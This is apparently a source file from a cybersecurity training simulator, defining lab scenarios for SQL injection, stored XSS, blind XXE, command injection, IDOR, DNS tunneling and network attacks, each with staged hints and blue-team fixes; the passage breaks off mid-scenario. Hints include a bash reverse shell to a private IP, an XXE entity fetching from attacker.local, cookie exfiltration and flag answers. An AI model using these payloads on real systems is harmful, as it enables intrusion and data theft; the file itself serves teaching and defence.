import { CustomScenarioCategory, CustomScenarioType } from '@/services/apiClient';
import { createHardwareNode, NetworkLink, NetworkNode } from '@/simulation/networkEngine';
import { NetworkWinConditions, WASM_DPI_TEMPLATES } from '@/simulation/wasmPacketHook';

export interface ForensicArtifacts {
  siemLogs: string[];
  packetHexOrSummary: string;
  sourceCodeSnippet: string;
}

export interface AttackStageConfig {
  title: string;
  objective: string;
  expectedPattern: string;
  simulatedResponse: string;
  hint: string;
  xp: number;
}

export interface RemediationCheckConfig {
  title: string;
  prompt: string;
  placeholder: string;
  expectedPattern: string;
  successMessage: string;
}

export interface ArenaNodeTemplate {
  id: string;
  label: string;
  role: string;
}

export interface ArenaRedCardTemplate {
  id: string;
  label: string;
  mitre: string;
  cost: number;
  damage: number;
  targetNode: string;
}

export interface ArenaBlueCardTemplate {
  id: string;
  label: string;
  cost: number;
  mitigation: string;
}

export interface ScenarioTemplate {
  id: string;
  label: string;
  domainTag: 'Web/API' | 'Network' | 'Cloud/DevSecOps' | 'AppSec' | 'Crypto';
  scenarioType: CustomScenarioType;
  category: CustomScenarioCategory;
  difficulty: 'beginner' | 'intermediate' | 'advanced';
  mitreId: string;
  cweId: string;
  cvssScore: number;
  cvssVector: string;
  title: string;
  description: string;
  solutionHint: string;
  forensicArtifacts: ForensicArtifacts;
  // wasm-code fields
  starterCode?: string;
  benignTests?: string[];
  adversarialTests?: string[];
  // attack-lab fields
  targetEndpoint?: string;
  vulnerableRequestSample?: string;
  simulatedTargetResponse?: string;
  expectedPayloadPattern?: string;
  flag?: string;
  objectives?: string[];
  stages?: AttackStageConfig[];
  remediationCheck?: RemediationCheckConfig;
  // arena-battle fields
  nodes?: ArenaNodeTemplate[];
  redAttacks?: ArenaRedCardTemplate[];
  blueDefenses?: ArenaBlueCardTemplate[];
  // network-range fields
  rangeNodes?: NetworkNode[];
  rangeLinks?: NetworkLink[];
  wasmScripts?: Record<string, string>;
  winConditions?: NetworkWinConditions;
}

export function getCvssBadgeMeta(score: number): {
  label: 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW';
  className: string;
} {
  if (score >= 9.0) {
    return {
      label: 'CRITICAL',
      className: 'bg-rose-500/20 border-rose-400/50 text-rose-300',
    };
  }
  if (score >= 7.0) {
    return {
      label: 'HIGH',
      className: 'bg-amber-500/20 border-amber-400/50 text-amber-300',
    };
  }
  if (score >= 4.0) {
    return {
      label: 'MEDIUM',
      className: 'bg-yellow-500/20 border-yellow-400/50 text-yellow-300',
    };
  }
  return {
    label: 'LOW',
    className: 'bg-emerald-500/20 border-emerald-400/50 text-emerald-300',
  };
}

export const SCENARIO_TEMPLATES: ScenarioTemplate[] = [
  // 1. Existing: SQLi Login Bypass
  {
    id: 'sqli-login-bypass',
    label: 'SQLi Login Bypass',
    domainTag: 'Web/API',
    scenarioType: 'attack-lab',
    category: 'web',
    difficulty: 'beginner',
    mitreId: 'T1190',
    cweId: 'CWE-89',
    cvssScore: 9.8,
    cvssVector: 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
    title: 'SQLi Authentication Bypass Lab',
    description:
      'Exploit an unparameterized SQL login query to enumerate the SQLite backend, bypass authentication as admin, and extract the flag.',
    solutionHint: "Inject `' OR '1'='1` or `admin' --` in the username field to short-circuit the password check.",
    targetEndpoint: 'POST /api/v1/auth/login',
    vulnerableRequestSample: '{"username": "admin", "password": "password123"}',
    simulatedTargetResponse:
      'HTTP/1.1 200 OK\n{"authenticated":true,"role":"admin","flag":"CYBERSIM{SQLI_LOGIN_BYPASS_VERIFIED}"}',
    expectedPayloadPattern: "('|\"|--|UNION\\s+SELECT|OR\\s+1=1)",
    flag: 'CYBERSIM{SQLI_LOGIN_BYPASS_VERIFIED}',
    objectives: [
      'Probe the login endpoint with a single quote to trigger a SQL syntax error',
      'Bypass authentication as admin without knowing the password',
      'Verify parameterized query remediation',
    ],
    forensicArtifacts: {
      siemLogs: [
        '[2026-11-30T10:11:02Z] WARN auth-api: SQLITE_ERROR near "admin\'" in query SELECT * FROM users WHERE username = \'admin\'\'',
        '[2026-11-30T10:11:18Z] INFO waf-edge: POST /api/v1/auth/login 200 OK (bypassed in dev-mode)',
      ],
      packetHexOrSummary:
        'POST /api/v1/auth/login HTTP/1.1 | Host: portal.cybersim.local | Content-Type: application/json | Body: {"username":"admin","password":"***"}',
      sourceCodeSnippet:
        "const sql = `SELECT id, role FROM users WHERE username = '${req.body.username}' AND password = '${req.body.password}'`;\nconst user = db.prepare(sql).get();",
    },
    stages: [
      {
        title: 'Stage 1: Recon & Error Trigger',
        objective: "Probe the username input with a quote character (`'`) to confirm SQL string interpolation.",
        expectedPattern: "('|%27)",
        simulatedResponse:
          "HTTP/1.1 500 Internal Server Error\n{\"error\":\"SQLITE_ERROR: unrecognized token: \\\"'\\\" near 'admin''\"}",
        hint: "Send `admin'` in the payload to break out of the SQL string literal.",
        xp: 25,
      },
      {
        title: 'Stage 2: Authentication Bypass',
        objective: "Inject a boolean tautology or SQL comment (`' OR '1'='1` or `admin'--`) to log in as admin.",
        expectedPattern: "(OR\\s+['\"]?1['\"]?=|admin['\"]?\\s*--)",
        simulatedResponse:
          'HTTP/1.1 200 OK\n{"authenticated":true,"user":"admin","sessionToken":"eyJ0eXAiOiJKV1Qi..."}',
        hint: "Try `{\"username\":\"admin' --\",\"password\":\"x\"}` or `' OR '1'='1`.",
        xp: 50,
      },
      {
        title: 'Stage 3: Post-Exploitation Flag Extraction',
        objective: 'Query the `secrets` table using `UNION SELECT` (or read `/api/admin/flag`) to retrieve the flag.',
        expectedPattern: '(UNION\\s+SELECT|/api/admin/flag|secrets)',
        simulatedResponse:
          'HTTP/1.1 200 OK\n{"rows":[{"key":"master_flag","value":"CYBERSIM{SQLI_LOGIN_BYPASS_VERIFIED}"}]}',
        hint: "Use `' UNION SELECT 1, value FROM secrets --`.",
        xp: 75,
      },
    ],
    remediationCheck: {
      title: 'Blue Team Patch: Parameterized Query',
      prompt: 'Write a parameterized SQLite/Node statement using `?` placeholders instead of template interpolation.',
      placeholder: "db.prepare('SELECT id, role FROM users WHERE username = ? AND password = ?').get(username, password)",
      expectedPattern: '(prepare\\s*\\([^)]*\\?[^)]*\\)|\\$1|bindParam)',
      successMessage: 'Verified! Parameterized placeholders eliminate SQL syntax injection.',
    },
  },

  // 2. Existing: ARP Pivot Arena
  {
    id: 'arp-pivot-arena',
    label: 'ARP Pivot Arena',
    domainTag: 'Network',
    scenarioType: 'arena-battle',
    category: 'network',
    difficulty: 'intermediate',
    mitreId: 'T1557.002',
    cweId: 'CWE-290',
    cvssScore: 8.1,
    cvssVector: 'AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N',
    title: 'ARP Poisoning & Lateral Pivot Arena',
    description:
      'Red Team poisons Layer-2 ARP caches to intercept east-west traffic while Blue Team enforces VLAN segmentation and Dynamic ARP Inspection.',
    solutionHint: 'Prioritize VLAN isolation on the App Cluster and rate-limit abnormal ARP broadcasts.',
    forensicArtifacts: {
      siemLogs: [
        '[NET-SW04] %DAI-4-DHCP_SNOOPING_DENY: Gratuitous ARP from MAC 00:0c:29:aa:bb:cc claiming 10.20.0.1',
        '[IDS] Lateral SMB probe detected from 10.20.0.44 -> 10.20.0.10:445',
      ],
      packetHexOrSummary:
        'ARP Reply: 10.20.0.1 is-at 00:0c:29:aa:bb:cc (spoofed gateway MAC) -> Target 10.20.0.44',
      sourceCodeSnippet:
        'switchport port-security maximum 2\nip arp inspection vlan 20\nip dhcp snooping',
    },
    nodes: [
      { id: 'edge-waf', label: 'Core Router', role: 'L3 Gateway' },
      { id: 'auth-gateway', label: 'RADIUS / NAC', role: '802.1X Auth' },
      { id: 'app-cluster', label: 'App Subnet', role: 'VLAN 20' },
      { id: 'core-vault', label: 'Backup NAS', role: 'Restricted Tier' },
    ],
    redAttacks: [
      { id: 'recon_scan', label: 'ARP Subnet Sweep', mitre: 'T1046', cost: 15, damage: 10, targetNode: 'app-cluster' },
      { id: 'craft_exploit', label: 'Gratuitous ARP Spoof', mitre: 'T1557.002', cost: 30, damage: 22, targetNode: 'auth-gateway' },
      { id: 'escalate_privileges', label: 'Pivot to Backup NAS', mitre: 'T1021', cost: 40, damage: 28, targetNode: 'core-vault' },
    ],
    blueDefenses: [
      { id: 'deploy_waf', label: 'Enable Dynamic ARP Inspection', cost: 25, mitigation: 'deploy_waf' },
      { id: 'enable_rate_limit', label: 'Throttle ARP Broadcasts', cost: 20, mitigation: 'enable_rate_limit' },
      { id: 'patch_endpoint', label: 'Isolate VLAN 20', cost: 40, mitigation: 'patch_endpoint' },
    ],
  },

  // 3. Existing: JWT Alg-None
  {
    id: 'jwt-alg-none',
    label: 'JWT Alg-None',
    domainTag: 'Crypto',
    scenarioType: 'wasm-code',
    category: 'crypto',
    difficulty: 'intermediate',
    mitreId: 'T1550.001',
    cweId: 'CWE-347',
    cvssScore: 9.1,
    cvssVector: 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N',
    title: 'JWT Algorithm Confusion & Alg-None Guard',
    description:
      'Harden verifyJwtHeader(headerJson) in the isolated Wasm VM to reject alg:"none" tokens and allow only RS256.',
    solutionHint: 'Parse headerJson safely, normalize alg with toUpperCase(), and strictly require header.alg === "RS256".',
    forensicArtifacts: {
      siemLogs: [
        '[AUTH] Accepted JWT with header {"alg":"none","typ":"JWT"} for sub=admin',
      ],
      packetHexOrSummary:
        'Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.',
      sourceCodeSnippet:
        'function verifyJwtHeader(headerJson) {\n  const h = JSON.parse(headerJson);\n  return Boolean(h && h.alg);\n}',
    },
    starterCode: `function verifyJwtHeader(headerJson) {\n  // Reject alg:"none" and enforce strict RS256\n  const header = JSON.parse(headerJson);\n  return Boolean(header && header.alg);\n}`,
    benignTests: [`verifyJwtHeader('{"alg":"RS256","typ":"JWT"}') === true`],
    adversarialTests: [
      `verifyJwtHeader('{"alg":"none","typ":"JWT"}') === false`,
      `verifyJwtHeader('{"alg":"HS256","typ":"JWT"}') === false`,
    ],
  },

  // 4. Existing: Ransomware C2
  {
    id: 'ransomware-c2',
    label: 'Ransomware C2',
    domainTag: 'Cloud/DevSecOps',
    scenarioType: 'arena-battle',
    category: 'malware',
    difficulty: 'advanced',
    mitreId: 'T1486',
    cweId: 'CWE-506',
    cvssScore: 9.6,
    cvssVector: 'AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H',
    title: 'Ransomware C2 Containment & Vault Defense',
    description:
      'Red Team simulates C2 beaconing and lateral encryption across corporate endpoints while Blue Team isolates subnets and rotates keys.',
    solutionHint: 'Block C2 egress immediately and rotate backup vault credentials before privilege escalation.',
    forensicArtifacts: {
      siemLogs: [
        '[EDR] vssadmin.exe delete shadows /all /quiet executed on WS-104',
        '[DNS] High-entropy TXT beacon to c2-node.bad-actor[.]tld every 3.0s',
      ],
      packetHexOrSummary:
        'TLSv1.3 ClientHello SNI=c2-node.bad-actor[.]tld -> 198.51.100.77:443 (JA3: 72a589da586844d7)',
      sourceCodeSnippet:
        'New-NetFirewallRule -DisplayName "Block-C2-Egress" -Direction Outbound -RemoteAddress 198.51.100.77 -Action Block',
    },
    nodes: [
      { id: 'edge-waf', label: 'Egress Proxy', role: 'C2 Sinkhole' },
      { id: 'auth-gateway', label: 'AD Domain', role: 'Kerberos / GPO' },
      { id: 'app-cluster', label: 'Workstation Fleet', role: 'Endpoints' },
      { id: 'core-vault', label: 'Immutable Backups', role: 'S3 Object Lock' },
    ],
    redAttacks: [
      { id: 'recon_scan', label: 'AD BloodHound Enum', mitre: 'T1087', cost: 15, damage: 10, targetNode: 'auth-gateway' },
      { id: 'craft_exploit', label: 'Deploy C2 Beacon', mitre: 'T1071', cost: 30, damage: 22, targetNode: 'app-cluster' },
      { id: 'escalate_privileges', label: 'Encrypt Backup Vault', mitre: 'T1486', cost: 40, damage: 30, targetNode: 'core-vault' },
    ],
    blueDefenses: [
      { id: 'deploy_waf', label: 'Sinkhole C2 Domain', cost: 25, mitigation: 'deploy_waf' },
      { id: 'enable_rate_limit', label: 'Quarantine Infected Host', cost: 20, mitigation: 'enable_rate_limit' },
      { id: 'patch_endpoint', label: 'Lock Immutable Vault', cost: 40, mitigation: 'patch_endpoint' },
    ],
  },

  // 5. Stored XSS & Session Hijack
  {
    id: 'stored-xss-session-hijack',
    label: 'Stored XSS & Session Hijack',
    domainTag: 'Web/API',
    scenarioType: 'attack-lab',
    category: 'web',
    difficulty: 'intermediate',
    mitreId: 'T1059.007',
    cweId: 'CWE-79',
    cvssScore: 8.8,
    cvssVector: 'AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N',
    title: 'Stored XSS & Admin Session Hijack',
    description:
      'Bypass a naive <script> filter in a support ticket comment form to exfiltrate an administrator session token.',
    solutionHint: 'Use an HTML event handler such as <img src=x onerror=fetch(...)> and read document.cookie.',
    targetEndpoint: 'POST /api/v1/tickets/comment',
    vulnerableRequestSample: '{"ticketId": 402, "comment": "Please check my invoice."}',
    simulatedTargetResponse:
      'HTTP/1.1 200 OK\n{"stored":true,"adminBotBeacon":"GET /collect?c=session=adm_991a;flag=CYBERSIM{STORED_XSS_COOKIE_THEFT}"}',
    expectedPayloadPattern: '(onerror|onload|<svg|<img|document\\.cookie)',
    flag: 'CYBERSIM{STORED_XSS_COOKIE_THEFT}',
    objectives: [
      'Confirm unsanitized HTML rendering in the ticket comment preview',
      'Bypass the naive <script> tag blocklist with an event-handler payload',
      'Exfiltrate the simulated admin session cookie and verify CSP/escaping remediation',
    ],
    forensicArtifacts: {
      siemLogs: [
        '[WAF] Blocked literal "<script>" in POST /api/v1/tickets/comment (Rule 941100)',
        '[PROXY] Admin headless browser rendered ticket #402 at 10:22:09Z',
      ],
      packetHexOrSummary:
        'POST /api/v1/tickets/comment HTTP/1.1 | Body: {"ticketId":402,"comment":"<b>hi</b>"} -> Reflected verbatim in DOM',
      sourceCodeSnippet:
        'const sanitized = input.replace(/<script>/gi, "");\ndocument.getElementById("comment-body").innerHTML = sanitized;',
    },
    stages: [
      {
        title: 'Stage 1: HTML Injection Probe',
        objective: 'Inject a benign HTML element (e.g. `<b>test</b>` or `<img src=x>`) to verify DOM rendering.',
        expectedPattern: '(<img|<svg|<b>|<i>|<div)',
        simulatedResponse: 'HTTP/1.1 201 Created\n{"renderedHtml":"<b>test</b>","wafBlocked":false}',
        hint: 'Submit `<img src=x>` to see if non-script HTML tags survive the filter.',
        xp: 25,
      },
      {
        title: 'Stage 2: Filter Bypass & JS Execution',
        objective: 'Trigger JavaScript execution using an inline event handler (`onerror` or `onload`).',
        expectedPattern: '(onerror|onload|onfocus)\\s*=',
        simulatedResponse:
          'HTTP/1.1 201 Created\n{"alertTriggered":true,"context":"admin_portal_dom"}',
        hint: 'Try `<img src=x onerror=alert(1)>` or `<svg onload=...>`.',
        xp: 50,
      },
      {
        title: 'Stage 3: Session Cookie Exfiltration',
        objective: 'Reference `document.cookie` to capture the admin session flag.',
        expectedPattern: 'document\\.cookie',
        simulatedResponse:
          'HTTP/1.1 200 OK\n[OOB Callback] /collect?cookie=CYBERSIM{STORED_XSS_COOKIE_THEFT}',
        hint: 'Include `document.cookie` inside your `onerror` payload.',
        xp: 75,
      },
    ],
    remediationCheck: {
      title: 'Blue Team Patch: Safe DOM Sink & HttpOnly',
      prompt: 'Replace `innerHTML` with a safe text sink (`textContent`) or DOMPurify sanitization.',
      placeholder: 'el.textContent = comment; // or DOMPurify.sanitize(comment)',
      expectedPattern: '(textContent|DOMPurify\\.sanitize|HttpOnly)',
      successMessage: 'Verified! Safe DOM text sinks and DOMPurify neutralize stored XSS.',
    },
  },

  // 6. Blind XXE Out-of-Band Exfiltration
  {
    id: 'blind-xxe-oob',
    label: 'Blind XXE OOB Exfil',
    domainTag: 'Web/API',
    scenarioType: 'attack-lab',
    category: 'web',
    difficulty: 'advanced',
    mitreId: 'T1005',
    cweId: 'CWE-611',
    cvssScore: 8.6,
    cvssVector: 'AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N',
    title: 'Blind XXE Out-of-Band Exfiltration',
    description:
      'Exploit an XML invoice parser with external entities enabled to read `/etc/cybersim/flag` via an out-of-band DTD callback.',
    solutionHint: 'Define <!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://attacker.local/oob.dtd"> %xxe; ]>.',
    targetEndpoint: 'POST /api/v1/invoices/import-xml',
    vulnerableRequestSample: '<?xml version="1.0"?><invoice><id>1001</id></invoice>',
    simulatedTargetResponse:
      'HTTP/1.1 200 OK\n[OOB HTTP Listener] GET /exfil?data=CYBERSIM{BLIND_XXE_OOB_EXFIL}',
    expectedPayloadPattern: '<!ENTITY.*SYSTEM|<!DOCTYPE',
    flag: 'CYBERSIM{BLIND_XXE_OOB_EXFIL}',
    objectives: [
      'Confirm XML DOCTYPE declarations are accepted by the parser',
      'Declare an external entity referencing a local file or OOB DTD',
      'Exfiltrate the file contents and disable external entities in remediation',
    ],
    forensicArtifacts: {
      siemLogs: [
        '[APP] libxml2 parsed external DTD reference from 10.0.4.12 (resolveExternals=true)',
      ],
      packetHexOrSummary:
        'POST /api/v1/invoices/import-xml | Content-Type: application/xml | <!DOCTYPE ...>',
      sourceCodeSnippet:
        'const doc = libxml.parseXml(req.body, { noent: true, dtdload: true });',
    },
    stages: [
      {
        title: 'Stage 1: DOCTYPE Acceptance Check',
        objective: 'Submit an XML payload with a `<!DOCTYPE>` declaration to confirm DTD parsing is enabled.',
        expectedPattern: '<!DOCTYPE',
        simulatedResponse: 'HTTP/1.1 200 OK\n{"parsed":true,"invoiceId":"1001"}',
        hint: 'Wrap `<invoice>` with `<!DOCTYPE invoice [ <!ENTITY test "ok"> ]>`.',
        xp: 25,
      },
      {
        title: 'Stage 2: External Entity Resolution',
        objective: 'Reference `SYSTEM "file:///etc/passwd"` or an OOB `http://` entity.',
        expectedPattern: '<!ENTITY\\s+.*SYSTEM\\s+["\'](file|http)://',
        simulatedResponse:
          'HTTP/1.1 200 OK\n[Egress Log] Outbound XML entity fetch triggered.',
        hint: 'Use `<!ENTITY xxe SYSTEM "file:///etc/cybersim/flag">`.',
        xp: 50,
      },
      {
        title: 'Stage 3: OOB Flag Exfiltration',
        objective: 'Target `/etc/cybersim/flag` or an OOB DTD URL (`oob.dtd`) to capture the secret.',
        expectedPattern: '(/etc/cybersim/flag|oob\\.dtd|parameter|php://filter)',
        simulatedResponse:
          'HTTP/1.1 200 OK\n[OOB HTTP] /exfil?d=CYBERSIM{BLIND_XXE_OOB_EXFIL}',
        hint: 'Reference `file:///etc/cybersim/flag` or `http://attacker.local/oob.dtd`.',
        xp: 75,
      },
    ],
    remediationCheck: {
      title: 'Blue Team Patch: Disable External Entities',
      prompt: 'Provide the hardened parser option or XML setting that disables external DTD loading.',
      placeholder: 'noent: false, dtdload: false // or disallow-doctype-decl=true',
      expectedPattern: '(noent:\\s*false|dtdload:\\s*false|disallow-doctype-decl)',
      successMessage: 'Verified! Disabling DTD loading and external entity expansion blocks XXE.',
    },
  },

  // 7. OS Command Injection & Reverse Shell
  {
    id: 'os-command-injection',
    label: 'OS Command Injection',
    domainTag: 'Web/API',
    scenarioType: 'attack-lab',
    category: 'system',
    difficulty: 'intermediate',
    mitreId: 'T1059.004',
    cweId: 'CWE-78',
    cvssScore: 9.8,
    cvssVector: 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
    title: 'OS Command Injection & Reverse Shell',
    description:
      'Exploit an unsanitized `ping` diagnostic endpoint to chain shell commands, read `/root/flag.txt`, and establish a reverse shell.',
    solutionHint: 'Chain commands using `;`, `&&`, or `$(...)`, e.g. `127.0.0.1; cat /root/flag.txt`.',
    targetEndpoint: 'POST /api/v1/network/ping',
    vulnerableRequestSample: '{"host": "127.0.0.1"}',
    simulatedTargetResponse:
      'PING 127.0.0.1: 56 data bytes\nCYBERSIM{CMD_INJECTION_RCE_SHELL}',
    expectedPayloadPattern: '(;|&&|\\|\\||\\$\\(|`)',
    flag: 'CYBERSIM{CMD_INJECTION_RCE_SHELL}',
    objectives: [
      'Break out of the ping argument with a shell metacharacter',
      'Execute `id` or `whoami` to confirm RCE',
      'Read `/root/flag.txt` or spawn a reverse shell callback',
    ],
    forensicArtifacts: {
      siemLogs: [
        '[AUDITD] execve("/bin/sh", ["-c", "ping -c 1 127.0.0.1"]) uid=0(root)',
      ],
      packetHexOrSummary:
        'POST /api/v1/network/ping HTTP/1.1 | {"host":"127.0.0.1"}',
      sourceCodeSnippet:
        'exec(`ping -c 1 ${req.body.host}`, (err, stdout) => res.send(stdout));',
    },
    stages: [
      {
        title: 'Stage 1: Shell Metacharacter Probe',
        objective: 'Append `; id` or `&& whoami` to test command chaining.',
        expectedPattern: '(;|&&|\\|\\|)\\s*(id|whoami|uname)',
        simulatedResponse: 'PING 127.0.0.1...\nuid=0(root) gid=0(root) groups=0(root)',
        hint: 'Send `127.0.0.1; id`.',
        xp: 25,
      },
      {
        title: 'Stage 2: Read Sensitive Flag File',
        objective: 'Use `cat /root/flag.txt` to extract the flag from the host.',
        expectedPattern: 'cat\\s+/root/flag\\.txt',
        simulatedResponse: 'CYBERSIM{CMD_INJECTION_RCE_SHELL}',
        hint: 'Send `127.0.0.1 && cat /root/flag.txt`.',
        xp: 50,
      },
      {
        title: 'Stage 3: Reverse Shell / Persistence Check',
        objective: 'Simulate a reverse shell stager (`bash -i` or `nc -e`) to demonstrate full host compromise.',
        expectedPattern: '(bash\\s+-i|nc\\s+-e|/dev/tcp/)',
        simulatedResponse: '[C2 Listener] Reverse shell connected from target 10.10.2.15 (uid=0)',
        hint: 'Send `127.0.0.1; bash -i >& /dev/tcp/10.10.0.5/4444 0>&1`.',
        xp: 75,
      },
    ],
    remediationCheck: {
      title: 'Blue Team Patch: Argument Array (execFile)',
      prompt: 'Replace `exec()` shell interpolation with `execFile` or `spawn` passing an argument array.',
      placeholder: "execFile('ping', ['-c', '1', host])",
      expectedPattern: '(execFile|spawn)\\s*\\(\\s*[\'"]ping[\'"]\\s*,\\s*\\[',
      successMessage: 'Verified! execFile/spawn with an argument array avoids spawning /bin/sh.',
    },
  },

  // 8. IDOR & Broken Object Level Auth (BOLA)
  {
    id: 'idor-bola-api',
    label: 'IDOR / BOLA API',
    domainTag: 'Web/API',
    scenarioType: 'attack-lab',
    category: 'web',
    difficulty: 'beginner',
    mitreId: 'T1078',
    cweId: 'CWE-639',
    cvssScore: 7.5,
    cvssVector: 'AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N',
    title: 'IDOR & Broken Object Level Authorization (BOLA)',
    description:
      'Enumerate sequential tenant invoice IDs on an API endpoint missing ownership checks to access confidential executive records.',
    solutionHint: 'Change `invoiceId=1042` to `1001` or `1` to fetch the admin tenant invoice.',
    targetEndpoint: 'GET /api/v1/tenants/invoices/{id}',
    vulnerableRequestSample: 'GET /api/v1/tenants/invoices/1042\nAuthorization: Bearer user_token_1042',
    simulatedTargetResponse:
      'HTTP/1.1 200 OK\n{"invoiceId":1001,"tenant":"exec-corp","flag":"CYBERSIM{BOLA_IDOR_ENUMERATED}"}',
    expectedPayloadPattern: '(1001|/1\\b|admin)',
    flag: 'CYBERSIM{BOLA_IDOR_ENUMERATED}',
    objectives: [
      'Inspect your own invoice resource ID (`/invoices/1042`)',
      'Tamper with the object ID to access another tenant record (`/invoices/1001`)',
      'Verify server-side ownership enforcement (`req.user.tenantId === invoice.tenantId`)',
    ],
    forensicArtifacts: {
      siemLogs: [
        '[API-GW] user_id=42 requested /api/v1/tenants/invoices/1001 -> 200 OK (owner_id=1)',
      ],
      packetHexOrSummary:
        'GET /api/v1/tenants/invoices/1042 HTTP/1.1 | Authorization: Bearer ...',
      sourceCodeSnippet:
        'app.get("/api/v1/tenants/invoices/:id", auth, (req, res) => {\n  return res.json(db.getInvoiceById(req.params.id));\n});',
    },
    stages: [
      {
        title: 'Stage 1: Baseline Object Inspection',
        objective: 'Request your authorized object `/api/v1/tenants/invoices/1042`.',
        expectedPattern: '1042',
        simulatedResponse: 'HTTP/1.1 200 OK\n{"invoiceId":1042,"tenant":"student-org","amount":120}',
        hint: 'Send `GET /api/v1/tenants/invoices/1042`.',
        xp: 25,
      },
      {
        title: 'Stage 2: Horizontal IDOR Enumeration',
        objective: 'Modify the ID to `1041` or `1001` to test missing object-level authorization.',
        expectedPattern: '(1041|1001|1000)',
        simulatedResponse:
          'HTTP/1.1 200 OK\n{"invoiceId":1001,"tenant":"exec-corp","secretNote":"Check /invoices/1 for master key"}',
        hint: 'Request `/api/v1/tenants/invoices/1001`.',
        xp: 50,
      },
      {
        title: 'Stage 3: Executive Record Flag Capture',
        objective: 'Access `/api/v1/tenants/invoices/1` to retrieve the executive flag.',
        expectedPattern: '(/invoices/1\\b|^1$)',
        simulatedResponse:
          'HTTP/1.1 200 OK\n{"invoiceId":1,"tenant":"root-org","flag":"CYBERSIM{BOLA_IDOR_ENUMERATED}"}',
        hint: 'Send `/api/v1/tenants/invoices/1`.',
        xp: 75,
      },
    ],
    remediationCheck: {
      title: 'Blue Team Patch: Ownership Enforcement',
      prompt: 'Write the authorization check comparing `req.user.id` / `tenantId` with the fetched resource owner.',
      placeholder: 'if (invoice.ownerId !== req.user.id) return res.status(403).end();',
      expectedPattern: '(ownerId|tenantId|userId).*(!==|!=).*req\\.user',
      successMessage: 'Verified! Server-side ownership checks prevent BOLA/IDOR.',
    },
  },

  // 9. DNS Tunneling & Covert Exfiltration
  {
    id: 'dns-tunneling-exfil',
    label: 'DNS Tunneling Exfil',
    domainTag: 'Network',
    scenarioType: 'attack-lab',
    category: 'network',
    difficulty: 'intermediate',
    mitreId: 'T1071.004',
    cweId: 'CWE-200',
    cvssScore: 7.4,
    cvssVector: 'AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:N/A:N',
    title: 'DNS Tunneling & Covert Data Exfiltration',
    description:
      'Bypass an HTTP egress firewall by encoding stolen credentials into hex/base32 DNS subdomain queries to an authoritative C2 resolver.',
    solutionHint: 'Encode the secret into a subdomain label such as `dig 4359424552.exfil.c2.local TXT`.',
    targetEndpoint: 'UDP/53 -> dns-resolver.corp.local',
    vulnerableRequestSample: 'dig status.corp.local A',
    simulatedTargetResponse:
      ';; ANSWER SECTION:\nexfil.c2.local. 60 IN TXT "ACK:CYBERSIM{DNS_COVERT_CHANNEL}"',
    expectedPayloadPattern: '(dig|nslookup).*\\.exfil\\.',
    flag: 'CYBERSIM{DNS_COVERT_CHANNEL}',
    objectives: [
      'Confirm outbound UDP/53 recursion is permitted past the HTTP proxy',
      'Construct a hex/base32-encoded subdomain query to `exfil.c2.local`',
      'Capture the C2 TXT acknowledgment flag and configure DNS RPZ blocking',
    ],
    forensicArtifacts: {
      siemLogs: [
        '[FW] Blocked HTTP POST to 203.0.113.99 (Policy: No-Direct-Egress)',
        '[DNS] Query allowed: *.c2.local via internal resolver 10.0.0.53',
      ],
      packetHexOrSummary:
        'DNS Standard Query 0x4a12 AAAA 61646d696e.exfil.c2.local -> 10.0.0.53:53',
      sourceCodeSnippet:
        'zone "exfil.c2.local" { type rpz; policy nxdomain; };',
    },
    stages: [
      {
        title: 'Stage 1: Verify Egress DNS Recursion',
        objective: 'Query `nslookup` or `dig` against `c2.local` to verify external DNS resolution works.',
        expectedPattern: '(dig|nslookup).*c2\\.local',
        simulatedResponse: ';; ANSWER SECTION:\nc2.local. 300 IN A 203.0.113.53',
        hint: 'Run `dig c2.local`.',
        xp: 25,
      },
      {
        title: 'Stage 2: Encode Payload in Subdomain',
        objective: 'Send an encoded subdomain label (e.g. `435942.exfil.c2.local`) via `dig` or `nslookup`.',
        expectedPattern: '[a-zA-Z0-9]{6,}\\.exfil\\.c2\\.local',
        simulatedResponse: ';; AUTHORITY: exfil.c2.local received chunk #1 (12 bytes)',
        hint: 'Try `dig 4359424552.exfil.c2.local`.',
        xp: 50,
      },
      {
        title: 'Stage 3: Retrieve C2 TXT Acknowledgment',
        objective: 'Query the `TXT` record on `exfil.c2.local` to receive the covert channel flag.',
        expectedPattern: 'TXT',
        simulatedResponse: ';; ANSWER SECTION:\nexfil.c2.local. 60 IN TXT "CYBERSIM{DNS_COVERT_CHANNEL}"',
        hint: 'Run `dig 4359424552.exfil.c2.local TXT`.',
        xp: 75,
      },
    ],
    remediationCheck: {
      title: 'Blue Team Patch: DNS RPZ Sinkhole',
      prompt: 'Write a DNS RPZ rule or firewall rule blocking high-entropy / `c2.local` queries.',
      placeholder: 'policy nxdomain // or block udp/53 external recursion',
      expectedPattern: '(nxdomain|rpz|block.*53|sinkhole)',
      successMessage: 'Verified! DNS RPZ sinkholing and entropy filtering block covert tunnels.',
    },
  },

  // 10. Rogue DHCP & BGP Route Hijack
  {
    id: 'rogue-dhcp-bgp-hijack',
    label: 'Rogue DHCP & BGP Hijack',
    domainTag: 'Network',
    scenarioType: 'arena-battle',
    category: 'network',
    difficulty: 'advanced',
    mitreId: 'T1557',
    cweId: 'CWE-300',
    cvssScore: 8.3,
    cvssVector: 'AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:H/A:N',
    title: 'Rogue DHCP & BGP Route Hijack',
    description:
      'Red Team injects rogue DHCP offers and forged BGP AS-PATH announcements while Blue Team enforces RPKI/ROA validation and DHCP snooping.',
    solutionHint: 'Deploy RPKI route origin validation and lock untrusted switch ports.',
    forensicArtifacts: {
      siemLogs: [
        '[BGP-CORE] Prefix 192.0.2.0/24 announced by unexpected AS64599 (RPKI: INVALID)',
        '[SW-ACCESS] Rogue DHCPOFFER from port Gi0/12',
      ],
